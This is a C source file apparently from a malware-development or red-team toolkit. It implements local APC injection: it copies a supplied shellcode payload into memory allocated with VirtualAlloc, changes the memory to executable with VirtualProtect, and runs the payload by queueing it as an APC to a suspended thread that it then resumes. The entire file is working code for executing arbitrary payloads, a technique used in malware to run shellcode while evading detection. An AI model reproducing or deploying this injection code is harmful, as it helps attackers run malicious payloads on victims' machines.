#include "ApcInjection.h"

VOID AlertableFunction(VOID)
{

	Sleep(1);

}

BOOLEAN
LocalApcInjection
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	HANDLE	ThreadHandle	= NULL;
	PVOID	PayloadBuffer	= NULL;
	DWORD	OldProtection	= 0;

	if ((PayloadBuffer = VirtualAlloc(NULL, PayloadSize, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE)) == NULL)
	{
		PRINT_ERROR("VirtualAlloc");
		return FALSE;
	}

	INFO("Successfully Allocated %zu Bytes to Payload Buffer!", PayloadSize);

	RtlCopyMemory(PayloadBuffer, Payload, PayloadSize);

	INFO("[0x%p] Payload Buffer Address", PayloadBuffer);

	if (!VirtualProtect(PayloadBuffer, PayloadSize, PAGE_EXECUTE_READ, &OldProtection))
	{
		PRINT_ERROR("VirtualProtect");
		return FALSE;
	}

	if ((ThreadHandle = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)AlertableFunction, NULL, CREATE_SUSPENDED, NULL)) == NULL)
	{
		PRINT_ERROR("CreateThread");
		return FALSE;
	}

	INFO("[0x%p] Thread Created!", ThreadHandle);

	if (!QueueUserAPC((PAPCFUNC)PayloadBuffer, ThreadHandle, 0))
	{
		PRINT_ERROR("QueueUserAPC");
		CloseHandle(ThreadHandle);
		return FALSE;
	}

	INFO("Waiting For Thread to Finish Executing...");

	ResumeThread(ThreadHandle);

	WaitForSingleObject(ThreadHandle, INFINITE);

	OKAY("DONE!");

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (PayloadBuffer)
		VirtualFree(PayloadBuffer, 0, MEM_RELEASE);

	return TRUE;

}